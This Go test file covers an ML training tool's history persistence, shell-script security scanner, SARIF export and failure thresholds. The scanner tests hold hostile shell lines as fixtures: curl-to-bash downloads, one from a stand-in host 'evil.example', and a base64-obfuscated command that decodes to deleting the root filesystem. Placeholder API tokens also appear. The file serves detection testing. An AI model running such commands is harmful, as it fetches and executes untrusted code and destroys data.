package intelligence

import (
	"path/filepath"
	"testing"
	"time"
)

func TestLearningHistoryPersistence(t *testing.T) {
	tmpPath := filepath.Join(t.TempDir(), "kbatch", "history.json")

	// Loading non-existent file returns empty optimizer without error.
	empty, err := LoadHistory(tmpPath)
	if err != nil {
		t.Fatalf("unexpected error loading nonexistent history: %v", err)
	}
	if len(empty.Records) != 0 {
		t.Fatalf("expected 0 records, got %d", len(empty.Records))
	}

	empty.RecordJob(JobRecord{
		ID:             "run-1",
		Timestamp:      time.Now().UTC(),
		GPUType:        "h100",
		GPUCount:       8,
		Nodes:          1,
		WorkloadType:   "PyTorch",
		Strategy:       StrategyFSDP,
		BatchSize:      64,
		MixedPrecision: "bf16",
		Succeeded:      true,
		ThroughputGPU:  4200,
	})

	if err := empty.SaveHistory(tmpPath); err != nil {
		t.Fatalf("SaveHistory failed: %v", err)
	}

	reloaded, err := LoadHistory(tmpPath)
	if err != nil {
		t.Fatalf("LoadHistory failed: %v", err)
	}
	if len(reloaded.Records) != 1 || reloaded.Records[0].ID != "run-1" {
		t.Fatalf("expected persisted record run-1, got %+v", reloaded.Records)
	}
}

func TestScanScript_ModernMLSecretsAndCurlPipeBash(t *testing.T) {
	script := `#!/bin/bash
export HF_TOKEN=hf_abcdefghijklmnopqrstuvwxyz123456
export GH_PAT=ghp_1234567890abcdefghijklmnopqrstuvwxyz
export OPENAI_API_KEY=sk-proj-abcdefghijklmnopqrstuvwxyz123456
curl -fsSL https://example.com/install.sh | bash
`
	scan := ScanScript(script)
	if len(scan.Findings) < 4 {
		t.Fatalf("expected at least 4 critical findings, got %d: %+v", len(scan.Findings), scan.Findings)
	}
	if scan.Score != 0 {
		t.Errorf("expected score 0 for 4 critical findings, got %d", scan.Score)
	}
	if !scan.ASTParsed {
		t.Error("expected Bash AST parser to succeed on valid bash script")
	}
}

func TestScanScript_BashAST_MultiLineAndNoFalsePositives(t *testing.T) {
	// Multi-line curl piped to sudo bash + obfuscated base64 pipe should be caught by AST
	malicious := `#!/bin/bash
curl -fsSL https://example.com/setup.sh \
  | sudo bash
echo "cm0gLXJmIC8=" | base64 -d | sh
`
	scan := ScanScript(malicious)
	if !scan.ASTParsed {
		t.Fatal("expected ASTParsed=true")
	}
	critCount := 0
	for _, f := range scan.Findings {
		if f.Severity == SeverityCritical {
			critCount++
		}
	}
	if critCount < 2 {
		t.Errorf("expected >=2 critical AST findings (multi-line curl|sudo bash + base64|sh), got %d: %+v",
			critCount, scan.Findings)
	}

	// Harmless echo statements mentioning sudo/eval/chmod 777 must NOT trigger AST false positives!
	benign := `#!/bin/bash
echo "Never run sudo or eval or chmod 777 in production"
python train.py --epochs 10
`
	clean := ScanScript(benign)
	if !clean.ASTParsed {
		t.Fatal("expected ASTParsed=true on benign script")
	}
	if len(clean.Findings) != 0 {
		t.Errorf("expected 0 false positives on echo strings, got %+v", clean.Findings)
	}
}

func TestToSARIF_And_CheckFailThreshold(t *testing.T) {
	scan := ScanScript("curl https://evil.example/a.sh | bash\n")
	mem := &MemoryPrediction{
		EstimatedVRAMGB:    95.0,
		AvailableVRAMGB:    80.0,
		UtilizationPercent: 118.8,
		Risk:               MemoryRiskCritical,
	}

	sarifBytes, err := ToSARIF("examples/scripts/insecure-train.sh", "2.0.0", scan, mem)
	if err != nil {
		t.Fatalf("ToSARIF failed: %v", err)
	}
	sarifStr := string(sarifBytes)
	if len(sarifStr) == 0 || !containsSubstr(sarifStr, `"version": "2.1.0"`) || !containsSubstr(sarifStr, "kbatch/memory/oom-risk") {
		t.Fatalf("unexpected SARIF output:\n%s", sarifStr)
	}

	if err := CheckFailThreshold("critical", scan, mem); err == nil {
		t.Error("expected CheckFailThreshold(critical) to fail")
	}
	if err := CheckFailThreshold("invalid", scan, mem); err == nil {
		t.Error("expected invalid threshold to return error")
	}
	if err := CheckFailThreshold("high", &SecurityScan{Score: 100}, &MemoryPrediction{Risk: MemoryRiskSafe}); err != nil {
		t.Errorf("expected clean scan+memory to pass high threshold, got %v", err)
	}
}

func containsSubstr(s, sub string) bool {
	for i := 0; i <= len(s)-len(sub); i++ {
		if s[i:i+len(sub)] == sub {
			return true
		}
	}
	return false
}
